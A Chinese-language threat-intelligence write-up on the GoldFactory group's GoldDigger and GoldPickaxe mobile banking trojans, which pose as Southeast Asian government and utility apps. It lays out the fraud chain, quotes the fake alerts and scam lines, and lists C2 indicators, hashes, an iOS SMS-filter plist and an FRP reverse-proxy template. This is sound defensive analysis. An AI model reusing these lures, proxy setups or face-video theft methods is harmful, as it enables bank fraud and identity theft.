# [事件] GoldDigger仿冒越南政务门户应用诱开无障碍与假客服弹窗盗刷

* **攻击类型**：跨平台移动银行木马体系（高仿应用商店 / 官方政务与电力应用侧载投毒 + 短信/社工引流 + 无障碍服务劫持与自动授权 + 假账户异常告警弹窗诱连内嵌 `Agora SDK` 实时假客服语音 + 3D 人脸活体视频窃取与 AI 换脸绕过刷脸认证 + iOS TestFlight / MDM 描述文件劫持）
* **活跃时间与地区**：2023 年中起活跃（2023 年 9 月捕获 `GoldDiggerPlus`/`GoldKefu`；2023 年 10 月 Group-IB 首次披露 `GoldDigger`；2023 年 11 月泰国网络警察发布假冒财政部养老金 MDM 诈骗警报；2024 年 2 月 Group-IB 披露背后团伙 `GoldFactory` 及跨平台家族 `GoldPickaxe`；2024–2025 年捕获扩展至拉美与菲律宾/印尼政务场景的在野样本） · 越南（定向攻击逾 50 家银行、电子钱包与加密钱包应用，2024 年 2 月媒体披露一名越南受害者在伪造公共服务软件完成人脸扫描后被盗转逾 40,000 美元）、泰国（伪装逾 20 款政府、金融与公共事业应用），并外溢至菲律宾、印度尼西亚等亚太及拉美地区
* **涉事软件与样本**：
  * **幕后团伙与家族矩阵**：`GoldFactory`（操中文的黑产有组织团伙，使用阿里云、ThinkPHP、Virbox Protector 加壳与 SRS 6.0.59 流媒体服务器；旗下包含 `GoldDigger`、`GoldDiggerPlus`、内置 `b.apk` 子包 `GoldKefu` 及跨平台变种 `GoldPickaxe.Android` / `GoldPickaxe.iOS`）
  * **伪装应用与载体**：越南政府信息门户（Vietnamese Government information portal）、越南地方电力公司、越南流行通讯应用图标（`GoldKefu` 伪装图标）；泰国「数字养老金（Digital Pension）」等逾 20 款泰国政务/金融/水电应用；菲律宾电子政务门户 `eGOVph`（`com.plofy.aow`）；印度尼西亚数字公民身份证 `Identitas Kependudukan Digital`（`com.zam.tquroa`）；哥伦比亚航空 `Avianca`（`org.swmuv.cfikb`）
  * **C2 与基础设施**：
    * WebSocket 指令端口：`8282`（Android）、`8383`（iOS）；RTMP 屏幕推流地址：`rtmp://18.142.163[.]73:1935/live/`；数据外传至阿里云对象存储（Alibaba Cloud Storage）
    * 通过 `Gname.com` 注册的 4–5 字符短域名 DGA C2：`ks8cb[.]cc`、`ms2ve[.]cc`、`zu7kt[.]cc`、`hds6y[.]cc`、`smgeo[.]cc`、`wbke[.]cc`、`www[.]dg1e[.]com`、`t8bc[.]xyz`、`bv8k[.]xyz`、`hzc5[.]xyz`、`wsy6[.]xyz`、`r6go[.]xyz`、`msc4[.]xyz`、`wts3[.]xyz`、`qskm[.]xyz`、`tp7s[.]xyz`、`vki9[.]xyz`、`bgt6[.]xyz`、`gt6ss[.]xyz`
  * **高危权限**：`BIND_ACCESSIBILITY_SERVICE`、`SYSTEM_ALERT_WINDOW`、`READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`、`READ_CONTACTS`、`CAMERA`、`RECORD_AUDIO`、`QUERY_ALL_PACKAGES`、`DISABLE_KEYGUARD`、`DUMP`
  * **SHA-256 哈希与本地样本归档**：
    * Group-IB 公开 IOC：`GoldDigger` `d8834a21bc70fbe202cb7c865d97301540d4c27741380e877551e35be1b7276b`、`GoldDiggerPlus` `b5dd9b71d2a359450d590bcd924ff3e52eb51916635f7731331ab7218b69f3b9`、`GoldPickaxe.Android` `b72d9a6bd2c350f47c06dfa443ff7baa59eed090ead34bd553c0298ad6631875`、`GoldPickaxe.iOS` `4571f8c8560a8a66a90763d7236f55273750cf8dd8f4fdf443b5a07d7a93a3df`
    * **本地实测在野样本**（均受 `libdpt` 原生壳保护）：
      * `com.plofy.aow`（`eGOVph`）：`c036132c2dbcc26afe2691532c84fa8e57bf59181d31b9abe7eaad31f73fa74c`（本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_c036132c2dbc_c036132c2dbcc26afe2691532c84fa8e57bf59181d31b9abe7eaad31f73fa74c.zip` 及 `payloads/GoldDigger_c036132c2dbcc26a.apk`）
      * `com.zam.tquroa`（`Identitas Kependudukan Digital`）：`c3d528b3cf8def7285977649e228dcf01847ce4f1432140cfa9a8067fd302ddb`（本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_GoldPickaxe_c3d528b3cf8d_c3d528b3cf8def7285977649e228dcf01847ce4f1432140cfa9a8067fd302ddb.zip` 及 `payloads/GoldDigger_GoldPickaxe_c3d528b3cf8def72.apk`）
      * `org.swmuv.cfikb`（`2de18464`）：`2de18464e34be5254a6f298e7968d9a867854321750d5e8ab2543865c2082406`（本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_2de18464e34b_2de18464e34be5254a6f298e7968d9a867854321750d5e8ab2543865c2082406.zip` 及 `payloads/GoldDigger_2de18464e34be525.apk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（短信钓鱼 + 高仿 Google Play / 政务落地页 + LINE / TestFlight / MDM 分发）

* **行为序列与强迫交互**：
  1. **Android 高仿商店与企业站投递（越南主线）**：受害者收到钓鱼短信或社交消息，点击后进入高仿 Google Play Store 或假冒企业/政务服务官网落地页（页面内置短脚本检测 `User-Agent`，若识别为苹果设备则直接隐藏页面内容），点击页面右侧小浮窗触发 URI `/image` 下载伪装为「越南政府信息门户」或「越南地方电力公司」的 APK 安装包；随后在泰国、菲律宾、印尼等地复用同一套高仿落地页与政务外壳（如泰国「Digital Pension」、菲律宾 `eGOVph`、印尼电子身份证 `Identitas Kependudukan Digital`）。
  2. **即时通讯一对一社工引导（泰国主线）**：以「电费退税」或「替家中长辈申领额外养老金补贴」为借口发送泰语短信，诱使受害者跳转 `LINE` 添加涉诈客服为好友，由精通当地语言的团队成员在聊天中逐步指导下载恶意应用（事后还会删除聊天记录毁证）。
  3. **iOS TestFlight 与 MDM 越权接管分支（`GoldPickaxe.iOS`）**：初期滥用 Apple 官方测试平台 TestFlight 分发链接 `https://testflight.apple.com/join/<ID>`；遭苹果审核下架后，团伙转为通过钓鱼网页配合完整泰语图文指南，诱导受害者在 Safari 中下载、信任并安装恶意**移动设备管理（MDM）配置描述文件**，随后借 MDM 下发安装伪装泰国政务服务的 `GoldPickaxe.iOS` 应用（并诱导手动开启 `MessageFilterExtension` 短信过滤扩展以转发未知发件人短信）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Group-IB 披露短信与社工话术）】**
> * 垃圾钓鱼短信声称可提供电费退税（`"claiming to offer tax refunds on electricity bills"`），点击链接即跳转 LINE 添加诈骗人员为好友并按指示安装应用。
> * 泰国网络警察 2023 年 11 月披露的 MDM 骗局中，犯罪分子冒充泰国财政部官员，声称目标受害者的年长亲属符合额外养老金领取条件，诱导其点击网站链接下载 MDM 配置文件并授予设备远程管理权限。

![阶段 1 实景（本机实拍）：GoldDigger / GoldPickaxe 印尼变种 c3d528b3 安装后在应用抽屉中伪装为“Identitas Kependudukan Digital”印尼官方数字身份证图标](../../../../assets/samples/android/c3d528b3cf8d_utg_storyboard.png)

---

#### 阶段 2：端内假登录采集与无障碍服务（Accessibility Service）诱导授权

* **行为序列与强迫交互**：
  1. 首次启动后，假政务/养老金应用先展示高度本地化的登录或激活界面（`GoldDiggerPlus` 与 `GoldPickaxe` 会要求输入用户名、手机号并设置应用登录密码，其中密码校验规则刻意禁止输入连续数字），借此筛选真实用户并收集关联银行账户的手机号线索。
  2. 提交基本信息后，应用立即跳转系统设置并弹窗诱导受害者开启**无障碍服务（Accessibility Service）**。
  3. 一旦获得无障碍权限，基础版 `GoldDigger` 会自动通过模拟点击为自身批量开启通知权限、隐藏最近任务卡片及后台常驻保活，并屏蔽超过 40 款手机杀毒软件（用户试图打开安全软件时强行跳转回桌面）；而升级版 `GoldDiggerPlus` 则改由 C2 下发指令（如 `googleplay_auth` 关闭 Google Play Protect、`install` 安装内置 `b.apk`、`sms_auth`、`alert_auth` 等）按需逐项自动授权，同时启动 `screen_recording` 通过 RTMP 实时回传屏幕画面。
* **真实诱骗原话 / 界面文案**：原文未披露 `GoldDigger` 请求无障碍权限弹窗的逐字提示语。

---

#### 阶段 3：内置客服子包 `GoldKefu` 拦截真银行并弹出「账户异常保护模式」假告警

* **行为序列与强迫交互**：
  1. `GoldDiggerPlus` 通过内置资源释放并安装第二个子包 `b.apk`（Group-IB 命名为 **`GoldKefu`**，源自代码中高频出现的中文拼音 `kefu` / 客服，图标伪装为越南流行即时通讯应用）。
  2. `GoldKefu` 每 500 毫秒轮询一次当前前台最近打开的应用：一旦检测到受害者尝试启动目标金融列表中的 10 家越南银行客户端（在初代 `GoldDigger` 中覆盖逾 50 家越南金融机构），不再只是简单退回桌面，而是直接拦截启动并弹出伪造的**「银行错误 / 账户保护模式」阻塞告警弹窗**，令受害者无法进入真实银行 App。
  3. 攻击者亦可通过 C2 主动下发 `send_call` 指令弹出高危恐吓告警（虚构巨额转账即将完成），催促受害者点击弹窗中的「联系银行客服」按钮；若受害者直接关闭告警框，客户端会向 C2 上报 `"用户主动关闭短信，但是能确认用户已读，可考虑主动出击"`，触发黑产话务员直接反呼介入。
* **真实诱骗原话 / 界面文案**：

> **【`GoldKefu` 拦截真银行时弹出的“账户异常保护模式”假告警逐字译文】**
> * `"Your bank account is in an unusual state. The protected mode is switched on. You can contact the bank customer service to unfreeze your account."`（“您的银行账户处于异常状态，已开启保护模式，您可以联系银行客服解冻账户。”——代码内置默认文案，支持 C2 下发本地化越南语/泰语文本动态覆盖）
>
> **【`GoldKefu` `send_call` 指令触发的恐吓型假弹窗默认文案译文】**
> * `"3 million Thai baht has been transferred to another person. The transaction will be completed in 10 minutes and if the transaction is not done by you, please contact bank customer service."`（“已向他人转账 300 万泰铢，交易将在 10 分钟内完成；若非您本人操作，请联系银行客服。”——按钮为 `"Contact bank customer service"` / “联系银行客服”）

---

#### 阶段 4：实时语音社工 / 伪造网银覆盖层 / 3D 人脸活体视频窃密与 AI 换脸盗刷

* **行为序列与强迫交互**：
  1. **路线 A · 键盘记录与伪造网银 WebFake 窃密**：`GoldDigger` 在目标越南银行打开时直接通过无障碍读取界面余额、2FA 第二凭证及键盘输入密码并回传 `/api/app/saveinputbk`；`GoldKefu` 则在收到 C2 `allow_alert` 指令后直接向受害者弹出内置的 10 家越南金融机构高仿网银钓鱼页面（WebFake）收割账号与密码，同时通过 `BroadcastReceiver` 拦截短信验证码。
  2. **路线 B · 排班制 `Agora SDK` 假客服实时通话社工**：当受害者在告警弹窗点击「联系客服」后，`GoldKefu` 会先校验当前时间是否处于团队设定的 **GMT+8 工作时段**（`/api/app/getworktime`）并查询空闲话务员（`/api/app/idleuser`）；随后调用集成的 **Agora 实时音视频 SDK** 拉取 `appId`、频道名与 Token 接入假客服语音通话频道，并在屏幕渲染伪造银行名称、号码与图标的通话界面（还支持 `transfer` 指令切换显示号码并播放等待音乐），由本地语种话务员实时诱导转账或套取口令。
  3. **路线 C · `GoldPickaxe` 3D 人脸活体视频与身份证件窃取（绕过泰国/越南刷脸转账认证）**：为突破泰国央行（2023 年 3 月要求单笔 ≥ 50,000 泰铢或单日 > 200,000 泰铢转账需人脸识别）及越南央行（计划 2024 年 4 月推行转账人脸认证）的生物识别防线，`GoldPickaxe` 通过 `upload_idcard` 与 `face` 指令在假政务 App 内诱导受害者拍摄身份证正反面照片、读取相册照片，并借助 Google ML Kit 引导完成眨眼、微笑、向左转头、向右转头、抬头、低头、张嘴等全套活体动作录制视频上传云端。随后在受害者手机上开启 **SOCKS5 本地代理（`127.0.0.1:1081`，基于 MicroSocks）+ Go 编写的 FRP 反向代理**，攻击者在自有设备安装银行 App 并借助 AI 换脸深度伪造视频与受害者设备出口 IP 代理绕过刷脸与风控完成盗刷。
* **真实诱骗原话 / 界面文案**：

> **【`GoldPickaxe` 人脸活体视频骗录提示文案】**
> * `"Please hold the camera steady"`（“请保持相机稳定”）、`"Please blink"`（“请眨眼”），以及引导微笑、向左/向右转头、上下点头与张嘴等动作指令。

---

### 真实样本静态逆向与代码对抗特征

* **反分析保护与跨平台通信架构**（Group-IB 逆向披露）：
  * **Virbox Protector 与畸形 BinaryXML**：`GoldDigger` 家族 Android 样本广泛使用 `Virbox Protector` 对 DEX、Assets 与原生库进行加密及虚拟化保护（含 Root/模拟器检测），并滥用 Android BinaryXML 解析缺陷干扰第三方工具解析 `AndroidManifest.xml`；本地捕获的跨区衍生实样（`c036132c`、`c3d528b3`、`2de18464`）则采用 `libdpt` 壳（如 `assets/vwwwwwvwww/{arm,arm64,x86,x86_64}/libdpt.so`）及随机命名原生 `.so` 保护主体代码。
  * **iOS 短信过滤扩展劫持配置**（`GoldPickaxe.iOS` `Info.plist`）：
    ```xml
    <key>NSExtension</key>
    <dict>
        <key>NSExtensionPrincipalClass</key>
        <string>MessageFilterExtension</string>
        <key>NSExtensionAttributes</key>
        <dict>
            <key>ILMessageFilterExtensionNetworkURL</key>
            <string>https://REDACTED/api/apple/sms_</string>
        </dict>
        <key>NSExtensionPointIdentifier</key>
        <string>com.apple.identitylookup.message-filter</string>
    </dict>
    ```
  * **iOS FRP 反向代理配置模板**（落地于 `Documents/newconfig.ini`，Android 端为 `config.ini`）：
    ```ini
    [common]
    server_addr = #server_addr
    server_port = #server_port
    token = #token
    [#adid]
    type = tcp
    local_ip = 127.0.0.1
    local_port = 1081
    remote_port = #remote_port
    ```
  * **简体中文开发调试残留证据**：Group-IB 在 `GoldPickaxe.iOS` 逆向出 `"上传失败: %@"`、`"上传文件进度: %f"`、`"收到消息: %@"`、`"断开重连，websocket is disconnected: %@"`、`"状态: %d"`、`"转换失败: %@"` 等日志串；在 `GoldKefu` 检出 `"用户主动关闭短信，但是能确认用户已读，可考虑主动出击"`；HTTP API 均以 RSA 加密传输结果（如 `/api/app/saveinputbk`、`/api/app/updatebanklogmm`、`/api/app/getworktime`、`/api/app/idleuser`）。
* **本地跨区衍生样本 Manifest 静态边界实证**：
  * `c036132c`（`com.plofy.aow` / `eGOVph`）、`c3d528b3`（`com.zam.tquroa` / `IKD`）、`2de18464`（`org.swmuv.cfikb`）三份本地实样均在 Manifest 中明文声明 `BIND_ACCESSIBILITY_SERVICE`、`SYSTEM_ALERT_WINDOW`、`READ_SMS`、`READ_CONTACTS`、`QUERY_ALL_PACKAGES` 等高敏权限组合，且存在 `login` / `cvv` 等凭据关键词命中，但由于 DEX 受 `libdpt` 加壳保护，深层解密逻辑需脱壳后方可动态还原。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Group-IB: Dissecting Android Trojan GoldDigger](https://www.group-ib.com/blog/golddigger-fraud-matrix)
  * [Group-IB: GoldFactory & GoldDiggerPlus Analysis](https://www.group-ib.com/blog/goldfactory-ios-trojan)
* **真实下载样本**：
  * MalwareBazaar / 在野捕获（`com.plofy.aow` / `eGOVph`）：SHA-256 `c036132c2dbcc26afe2691532c84fa8e57bf59181d31b9abe7eaad31f73fa74c`
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_c036132c2dbc_c036132c2dbcc26afe2691532c84fa8e57bf59181d31b9abe7eaad31f73fa74c.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldDigger_c036132c2dbcc26a.apk`
  * 在野捕获（`com.zam.tquroa` / `Identitas Kependudukan Digital`）：SHA-256 `c3d528b3cf8def7285977649e228dcf01847ce4f1432140cfa9a8067fd302ddb`
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_GoldPickaxe_c3d528b3cf8d_c3d528b3cf8def7285977649e228dcf01847ce4f1432140cfa9a8067fd302ddb.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldDigger_GoldPickaxe_c3d528b3cf8def72.apk`
  * MalwareBazaar（`org.swmuv.cfikb`）：SHA-256 `2de18464e34be5254a6f298e7968d9a867854321750d5e8ab2543865c2082406`
    * 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/GoldDigger_2de18464e34b_2de18464e34be5254a6f298e7968d9a867854321750d5e8ab2543865c2082406.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/GoldDigger_2de18464e34be525.apk`
